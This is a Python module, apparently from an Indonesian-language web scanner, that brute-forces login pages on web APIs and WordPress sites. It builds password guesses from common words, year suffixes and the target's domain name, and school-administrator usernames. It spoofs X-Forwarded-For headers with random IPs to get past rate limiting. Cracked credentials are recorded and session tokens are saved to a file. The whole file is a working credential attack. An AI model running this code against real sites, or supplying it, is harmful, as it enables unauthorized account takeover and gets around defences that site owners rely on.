import json
import random
import re

from core import add_finding, log, profile_extra, set_module

LOGIN_CANDIDATES = ["/api/auth/login", "/api/login", "/api/auth/signin",
                    "/api/users/login", "/api/user/login", "/login", "/wp-login.php"]

ROLE_WORDS = ["admin", "info", "spmb", "tu", "kepala", "operator", "humas", "ppdb", "webmaster"]

LOGIN_WORDS = [
    # dasar umum (tanpa kata industri)
    "admin", "administrator", "root", "password", "pass", "qwerty", "letmein",
    "welcome", "rahasia", "master", "superadmin", "webadmin", "operator",
    "indonesia", "bismillah", "juara", "prestasi",
]
_SUFFIXES = ["", "123", "1234", "12345", "!", "@123", "#123", "321", "_123",
             "@2023", "@2024", "@2025", "@2026", "2023", "2024", "2025", "2026",
             "2024!", "2025!", "2026!"]
_BASES = list(LOGIN_WORDS)
LOGIN_WORDS = list(dict.fromkeys(
    [w + s for s in _SUFFIXES for w in _BASES]          # suffix-luar: base umum selalu di depan
    + [w.capitalize() + s for s in ("", "2024", "2025", "2026", "!") for w in _BASES[:20]]
    + [w.upper() for w in _BASES[:10]]
))

import data as _data


def domain_words(host):
    """Turunkan kandidat password dari nama domain (adaptif, tanpa hardcode)."""
    host = (host or "").split(":")[0]
    labels = [x for x in host.split(".") if x and x not in ("www", "com", "net", "org",
                                                            "id", "co", "sch", "ac", "go", "my")]
    bases = []
    for lab in labels:
        bases.append(lab)
        bases.append(lab.replace("-", ""))
        bases.append(lab.replace("-", "_"))
        bases += [p for p in lab.split("-") if p]
    bases = list(dict.fromkeys(b for b in bases if len(b) >= 3))
    out = []
    for b in bases:
        out += [b, b.capitalize(), b.upper()]
        for y in ("2024", "2025", "2026", "123", "1234", "!", "@123", "#123"):
            out.append(b + y)
    return list(dict.fromkeys(out))


def _wordlist(size):
    """Base umum + base profil, diekspansi suffix (suffix-luar) agar kata penting
    muncul lebih awal meski `size` kecil."""
    bases = list(dict.fromkeys(_BASES + profile_extra("login")))
    words = []
    for suf in _SUFFIXES:
        for b in bases:
            words.append(b + suf)
    for suf in ("", "2024", "2025", "2026", "!"):
        for b in bases:
            words.append(b.capitalize() + suf)
    for b in bases:
        words.append(b.upper())
    words = list(dict.fromkeys(words))
    from core import get_custom_wordlist
    cw = get_custom_wordlist()
    words = list(dict.fromkeys(cw + words))
    words += [p for _u, p in _data.DEFAULT_CREDS]
    return words[:max(size, len(cw))]


def _login_shape(session, root, ep, timeout):
    """Deteksi skema body yang diterima (JSON email/password vs form)."""
    payloads = [
        ("json", {"email": "x@x.xy", "password": "z"}),
        ("json", {"username": "x", "password": "z"}),
        ("form", {"user": "x", "pass": "z"}),
        ("form", {"email": "x@x.xy", "password": "z"}),
    ]
    for kind, body in payloads:
        try:
            if kind == "json":
                r = session.post(root + ep, json=body, timeout=timeout, verify=False)
            else:
                r = session.post(root + ep, data=body, timeout=timeout, verify=False)
        except Exception:
            continue
        ct = r.headers.get("Content-Type", "").lower()
        if r.status_code in (400, 401, 422, 200) and ("json" in ct or r.status_code == 401):
            user_field = "email" if "email" in body else ("username" if "username" in body else ("user" if "user" in body else "email"))
            return kind, user_field, list(body.keys())
    return None, None, []


def _wp_detect(session, root, timeout):
    try:
        r = session.get(root + "/wp-login.php", timeout=timeout, verify=False)
    except Exception:
        return False
    return (r is not None and r.status_code == 200
            and ("wp-submit" in (r.text or "") or "user_login" in (r.text or "")))


def _wp_brute(root, session, timeout, size):
    """Brute WordPress: field log/pwd, sukses = 302 ke wp-admin / cookie login."""
    host = re.sub(r"^https?://", "", root).split("/")[0].split(":")[0]
    base = host.split(".")[0]
    users = ["admin", "administrator", "info", "editor", "author", "webmaster",
             "redaksi", "operator", base]
    words = list(dict.fromkeys(domain_words(host) + _wordlist(size)))[:size]
    log(f"Brute WP: endpoint /wp-login.php · {len(users)} user × {len(words)} password", "cyan")
    tries = 0
    for user in users:
        for pw in words:
            tries += 1
            xff = f"10.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"
            data = {"log": user, "pwd": pw, "wp-submit": "Log In",
                    "redirect_to": root.rstrip("/") + "/wp-admin/", "testcookie": "1"}
            try:
                r = session.post(root + "/wp-login.php", data=data,
                                 headers={"X-Forwarded-For": xff, "X-Real-IP": xff},
                                 timeout=timeout, verify=False, allow_redirects=False)
            except Exception:
                continue
            if r is None:
                continue
            if r.status_code == 429:
                continue
            cookies = r.headers.get("Set-Cookie", "") or ""
            loc = r.headers.get("Location", "") or ""
            ok = ("wordpress_logged_in" in cookies) or (
                r.status_code in (302, 303) and "wp-admin" in loc and "login" not in loc)
            if ok:
                add_finding("CRITICAL", "Kredensial login valid (brute)",
                            f"WordPress {user}:{pw} diterima (/wp-login.php)",
                            "/wp-login.php", confidence="confirmed",
                            proof={"user": user, "password": pw, "location": loc[:120]})
                log(f"Brute WP: KETEMU {user}:{pw}", "red")
                return (user, pw)
        log(f"Brute WP: user `{user}` selesai ({len(words)} tebakan)", "cyan")
    log(f"Brute WP: {tries} percobaan, tidak ada kredensial", "green")
    return None


def run_brute(root, session, timeout=12, size=800, stop_on_hit=True):
    set_module("brute")
    ep = None
    for p in LOGIN_CANDIDATES:
        try:
            r = session.post(root + p, json={"email": "x@x.xy", "password": "z"}, timeout=timeout, verify=False)
            if r.status_code in (400, 401, 422, 200):
                ep = p
                break
        except Exception:
            continue
    if not ep:
        log("Brute: endpoint login tidak ditemukan", "yellow")
        return None

    if ep == "/wp-login.php" or _wp_detect(session, root, timeout):
        return _wp_brute(root, session, timeout, size)

    kind, user_field, keys = _login_shape(session, root, ep, timeout)
    if not kind:
        log("Brute: skema body tak dikenali (bukan JSON/401) — coba WordPress?", "yellow")
        if _wp_detect(session, root, timeout):
            return _wp_brute(root, session, timeout, size)
        return None
    log(f"Brute: endpoint {ep} · skema {kind} · field {user_field} · {size} tebakan", "cyan")
    pw_field = "password" if "password" in keys else ("pass" if "pass" in keys else "password")

    host = re.sub(r"^https?://", "", root).split("/")[0]
    domain = host.split(":")[0]
    users = [f"{w}@{domain}" for w in ROLE_WORDS] + [domain]

    words = list(dict.fromkeys(domain_words(domain) + _wordlist(size)))[:size]
    tries = 0
    for user in users:
        for pw in words:
            tries += 1
            xff = f"10.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"
            headers = {"X-Forwarded-For": xff, "X-Real-IP": xff}
            body = {user_field: user, pw_field: pw}
            try:
                if kind == "json":
                    r = session.post(root + ep, json=body, headers=headers, timeout=timeout, verify=False)
                else:
                    r = session.post(root + ep, data=body, headers=headers, timeout=timeout, verify=False)
            except Exception:
                continue
            if r.status_code == 429:
                log(f"Brute: 429 setelah {tries} percobaan, lanjut XFF berikutnya", "cyan")
                continue
            text = r.text[:5000]
            if '"token"' in text or (r.status_code == 200 and re.search(r"(dashboard|selamat datang|logout)", text, re.I)):
                tok = re.search(r'"token"\s*:\s*"([^"]+)"', text)
                if tok:
                    open(".workdir/token.txt", "w").write(tok.group(1))
                add_finding("CRITICAL", "Kredensial login valid (brute)",
                            f"{user}:{pw} diterima di {ep} (token disimpan .workdir/token.txt)",
                            ep, confidence="confirmed",
                            proof={"user": user, "password": pw, "status": r.status_code})
                return (user, pw)
        log(f"Brute: user `{user}` selesai ({len(words)} tebakan)", "cyan")
    log(f"Brute: {tries} percobaan, tidak ada kredensial", "green")
    return None
